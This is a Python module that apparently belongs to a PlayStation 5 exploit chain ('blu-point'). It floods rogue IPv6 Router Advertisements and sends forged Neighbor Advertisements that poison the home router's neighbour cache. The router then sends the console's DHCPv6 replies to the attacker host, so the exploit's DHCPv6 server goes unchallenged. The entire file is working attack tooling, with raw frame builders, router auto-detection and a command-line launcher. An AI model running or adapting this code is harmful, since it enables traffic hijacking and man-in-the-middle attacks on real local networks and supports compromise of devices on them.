#!/usr/bin/env python3
"""Wi-Fi / shared-LAN workaround for the blu-point host chain.

Why
---
The exploit must be the only DHCPv6 server the PS5 talks to. The PS5 sends a
Solicit to ff02::1:2 and every DHCPv6 server on the link answers. On a home
LAN the router is also a DHCPv6 server: the PS5 accepts the router's
Advertise and Reply, and on Wi-Fi that reply is unicast to the PS5
link-local, so the host never sees it either. The exploit looks blind.

Two datagram tricks fix this from the host, with no router reconfiguration
and no cable:

1. RA flood (10 Hz, M=1 O=1). The console starts its DHCPv6 client and sends
   a Solicit after it sees an RA with the M flag. exploit.py sends one RA
   every 2 s, which often misses the short boot window. The guard sends the
   same RA every 100 ms while it is armed.
2. Neighbour Advertisement (ND) poison. The guard sends unsolicited NAs
   (type 136, Override flag) to the router for the PS5 link-local address,
   with the host MAC as target link-layer address. The router then sends
   PS5-bound unicast Advertise/Reply packets to the host MAC. The PS5 only
   sees the host's Advertise, so the exploit wins the exchange.

stop() (and the context manager) restores the real router mapping with an NA
that carries the PS5 MAC.

The PS5 and the host must still share the Layer-2 segment: the trick changes
who receives the router's reply, not the reachability.

Standalone use (diagnostics):

    sudo python3 wifi_l2.py --iface wlan0 --ps5-mac aa:bb:cc:dd:ee:ff --duration 600
"""
import argparse
import ipaddress
import socket
import struct
import subprocess
import threading
import time

RA_PREFIX = "2001:0d20::"     # same prefix exploit.py advertises
RA_INTERVAL = 0.1             # seconds between RAs
NA_INTERVAL = 0.1             # seconds between ND poison rounds
ETH_IPV6 = 0x86DD
ETH_RA_DST = b"\x33\x33\x00\x00\x00\x01"      # 33:33:00:00:00:01
ALL_NODES = "ff02::1"
ICMP6_RA = 134
ICMP6_NA = 136
NA_FLAG_OVERRIDE = 0x20000000
OPT_SLLA = 1
OPT_TLLA = 2
OPT_PREFIX = 3


def mac_to_link_local(mac):
    """Derive the IPv6 link-local address from a MAC (EUI-64, U/L bit flipped)."""
    if not mac:
        return None
    compact = mac.replace(":", "").replace("-", "").strip()
    if len(compact) != 12:
        return None
    try:
        b = bytes.fromhex(compact)
    except ValueError:
        return None
    b0 = b[0] ^ 0x02
    # Canonical form (RFC 5952) so string comparison with inet_ntop works
    # even when the first hextet has a leading zero (e.g. fe80::2e4:...).
    return str(ipaddress.IPv6Address(
        f"fe80::{b0:02x}{b[1]:02x}:{b[2]:02x}ff:fe{b[3]:02x}:{b[4]:02x}{b[5]:02x}"))


def mac_bytes(mac):
    compact = mac.replace(":", "").replace("-", "").strip()
    if len(compact) != 12:
        raise ValueError(f"invalid MAC address: {mac!r}")
    return bytes.fromhex(compact)


def checksum6(src, dst, payload):
    """ICMPv6 checksum over the IPv6 pseudo-header and the ICMPv6 payload."""
    pseudo = src + dst + struct.pack("!I", len(payload)) + b"\x00\x00\x00\x3a"
    data = pseudo + payload
    if len(data) & 1:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def _v6_header(src_ip, dst_ip, payload_len):
    return struct.pack("!IHBB", 0x60000000, payload_len, 58, 255) + src_ip + dst_ip


def build_ra(src_mac, src_ip=None, prefix=RA_PREFIX):
    """Ethernet frame: ICMPv6 Router Advertisement, M=1 O=1, prefix + SLLA."""
    mac = mac_bytes(src_mac)
    if src_ip is None:
        src_ip = mac_to_link_local(src_mac)
    src = socket.inet_pton(socket.AF_INET6, src_ip)
    dst = socket.inet_pton(socket.AF_INET6, ALL_NODES)
    icmp = struct.pack("!BBHBBHII", ICMP6_RA, 0, 0, 64, 0xC0, 1800, 0, 0)
    icmp += struct.pack("!BBBBIII", OPT_PREFIX, 4, 64, 0xC0, 7200, 3600, 0)
    icmp += socket.inet_pton(socket.AF_INET6, prefix)
    icmp += struct.pack("!BB", OPT_SLLA, 1) + mac
    csum = checksum6(src, dst, icmp)
    icmp = icmp[:2] + struct.pack("!H", csum) + icmp[4:]
    v6 = _v6_header(src, dst, len(icmp))
    return ETH_RA_DST + mac + struct.pack("!H", ETH_IPV6) + v6 + icmp


def build_na(src_ip, dst_ip, src_mac, dst_mac, target_ip, tlla_mac):
    """Ethernet frame: unsolicited ICMPv6 Neighbor Advertisement (Override).

    src_ip is the address the router must map (usually the PS5 link-local);
    tlla_mac is the MAC the router stores for it.
    """
    src = socket.inet_pton(socket.AF_INET6, src_ip)
    dst = socket.inet_pton(socket.AF_INET6, dst_ip)
    target = socket.inet_pton(socket.AF_INET6, target_ip)
    icmp = struct.pack("!BBHI", ICMP6_NA, 0, 0, NA_FLAG_OVERRIDE)
    icmp += target
    icmp += struct.pack("!BB", OPT_TLLA, 1) + mac_bytes(tlla_mac)
    csum = checksum6(src, dst, icmp)
    icmp = icmp[:2] + struct.pack("!H", csum) + icmp[4:]
    v6 = _v6_header(src, dst, len(icmp))
    return (mac_bytes(dst_mac) + mac_bytes(src_mac)
            + struct.pack("!H", ETH_IPV6) + v6 + icmp)


def parse_default_router_ll(text):
    """Router link-local from `ip -6 route show default dev <iface>` output."""
    for line in text.splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[0] == "default" and parts[1] == "via":
            try:
                return str(ipaddress.IPv6Address(parts[2]))
            except ValueError:
                continue
    return None


def parse_neigh_mac(text, ll):
    """`lladdr <mac>` for `ll` from `ip -6 neigh show <ll> dev <iface>` output."""
    try:
        want = str(ipaddress.IPv6Address(ll))
    except ValueError:
        return None
    for line in text.splitlines():
        parts = line.split()
        if not parts:
            continue
        try:
            have = str(ipaddress.IPv6Address(parts[0]))
        except ValueError:
            continue
        if have != want or "lladdr" not in parts:
            continue
        i = parts.index("lladdr")
        if i + 1 < len(parts):
            return parts[i + 1].lower()
    return None


def _run(cmd):
    try:
        return subprocess.run(cmd, capture_output=True, text=True,
                              timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return ""


def iface_mac(iface):
    try:
        with open(f"/sys/class/net/{iface}/address") as fh:
            return fh.read().strip().lower()
    except OSError:
        return None


def iface_link_local(iface):
    """Our own link-local on `iface` (first scope-link address)."""
    out = _run(["ip", "-6", "-o", "addr", "show", "dev", iface, "scope", "link"])
    for line in out.splitlines():
        parts = line.split()
        if "inet6" in parts:
            addr = parts[parts.index("inet6") + 1].split("/")[0]
            try:
                return str(ipaddress.IPv6Address(addr))
            except ValueError:
                continue
    mac = iface_mac(iface)
    return mac_to_link_local(mac) if mac else None


def detect_router(iface):
    """Return (router_link_local, router_mac) from the kernel tables."""
    ll = parse_default_router_ll(
        _run(["ip", "-6", "route", "show", "default", "dev", iface]))
    if not ll:
        return None, None
    mac = parse_neigh_mac(
        _run(["ip", "-6", "neigh", "show", ll, "dev", iface]), ll)
    return ll, mac


class L2Guard:
    """Send fast RAs and ND-poison NAs while the exploit runs."""

    def __init__(self, iface, ps5_mac=None, ps5_ll=None, router_ll=None,
                 router_mac=None, extra_targets=(), ra_interval=RA_INTERVAL,
                 na_interval=NA_INTERVAL, enable_ra=True, enable_na=True,
                 log=print):
        self.iface = iface
        self.ps5_mac = ps5_mac
        self.ps5_ll = ps5_ll
        self.router_ll = router_ll
        self.router_mac = router_mac
        self.extra_targets = list(extra_targets or ())
        self.ra_interval = ra_interval
        self.na_interval = na_interval
        self.enable_ra = enable_ra
        self.enable_na = enable_na
        self.log = log
        self._stop = None
        self._sock = None
        self._threads = []
        self._ra_frame = None
        self._poison_frames = []
        self._restore_frames = []

    # -- frame preparation -------------------------------------------------

    def _prepare(self):
        our_mac = iface_mac(self.iface)
        if not our_mac:
            raise RuntimeError(f"cannot read the MAC address of {self.iface}")
        self.our_mac = our_mac

        if self.ps5_mac and not self.ps5_ll:
            self.ps5_ll = mac_to_link_local(self.ps5_mac)

        if self.enable_ra:
            our_ll = iface_link_local(self.iface)
            self._ra_frame = build_ra(our_mac, src_ip=our_ll)

        if not self.enable_na:
            return
        router_ll, router_mac = self.router_ll, self.router_mac
        if not router_ll or not router_mac:
            found_ll, found_mac = detect_router(self.iface)
            router_ll = router_ll or found_ll
            router_mac = router_mac or found_mac
            self.router_ll, self.router_mac = router_ll, router_mac
        if not self.ps5_ll:
            self.log("[l2] ND poison skipped: no PS5 link-local "
                     "(set PS5_MAC / --ps5-mac)")
            return
        if not router_ll or not router_mac:
            self.log("[l2] ND poison skipped: router link-local/MAC not found "
                     "(set --router-ll / --router-mac)")
            return
        targets = [self.ps5_ll] + self.extra_targets
        for target in targets:
            self._poison_frames.append(
                build_na(target, router_ll, our_mac, router_mac,
                         target, our_mac))
            if self.ps5_mac:
                self._restore_frames.append(
                    build_na(target, router_ll, self.ps5_mac, router_mac,
                             target, self.ps5_mac))

    # -- lifecycle ---------------------------------------------------------

    def start(self):
        self._prepare()
        self._sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        self._sock.bind((self.iface, 0))
        self._stop = threading.Event()
        if self._ra_frame is not None:
            self.log(f"[l2] RA flood every {self.ra_interval:.2f}s on {self.iface} "
                     f"(M=1 O=1 prefix={RA_PREFIX}/64)")
            self._spawn(self._ra_loop)
        if self._poison_frames:
            self.log(f"[l2] ND poison: {self.ps5_ll} -> router {self.router_ll} "
                     f"(MAC {self.our_mac}) every {self.na_interval:.2f}s")
            self._spawn(self._na_loop)
        return self

    def stop(self):
        if self._stop is not None:
            self._stop.set()
        for t in self._threads:
            t.join(timeout=2)
        self._threads = []
        if self._sock is not None:
            if self._restore_frames:
                for _ in range(5):
                    for frame in self._restore_frames:
                        self._send(frame)
                    time.sleep(0.05)
                self.log(f"[l2] ND mapping restored for {self.ps5_ll}")
            self._sock.close()
            self._sock = None
        self._stop = None

    def __enter__(self):
        return self.start()

    def __exit__(self, *exc):
        self.stop()

    # -- threads -----------------------------------------------------------

    def _spawn(self, target):
        t = threading.Thread(target=target, daemon=True)
        t.start()
        self._threads.append(t)

    def _send(self, frame):
        try:
            self._sock.send(frame)
        except OSError:
            pass

    def _ra_loop(self):
        while not self._stop.is_set():
            self._send(self._ra_frame)
            self._stop.wait(self.ra_interval)

    def _na_loop(self):
        while not self._stop.is_set():
            for frame in self._poison_frames:
                self._send(frame)
            self._stop.wait(self.na_interval)


def main():
    ap = argparse.ArgumentParser(description="Blu-point Wi-Fi / router-DHCPv6 workaround: fast RA flood + ND poison.")
    ap.add_argument("--iface", required=True, help="interface facing the PS5")
    ap.add_argument("--ps5-mac", help="PS5 MAC address (derives the link-local)")
    ap.add_argument("--ps5-ll", help="PS5 IPv6 link-local (overrides --ps5-mac)")
    ap.add_argument("--router-ll", help="router link-local (default: default IPv6 route)")
    ap.add_argument("--router-mac", help="router MAC (default: IPv6 neighbour table)")
    ap.add_argument("--target", action="append", default=[],
                    help="extra PS5 address to poison (repeatable, e.g. a global address)")
    ap.add_argument("--ra-interval", type=float, default=RA_INTERVAL)
    ap.add_argument("--na-interval", type=float, default=NA_INTERVAL)
    ap.add_argument("--no-ra", action="store_true")
    ap.add_argument("--no-na", action="store_true")
    ap.add_argument("--duration", type=float, default=600.0)
    args = ap.parse_args()

    guard = L2Guard(args.iface, ps5_mac=args.ps5_mac, ps5_ll=args.ps5_ll,
                    router_ll=args.router_ll, router_mac=args.router_mac,
                    extra_targets=args.target, ra_interval=args.ra_interval,
                    na_interval=args.na_interval, enable_ra=not args.no_ra,
                    enable_na=not args.no_na)
    guard.start()
    try:
        deadline = time.time() + args.duration
        while time.time() < deadline:
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        guard.stop()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
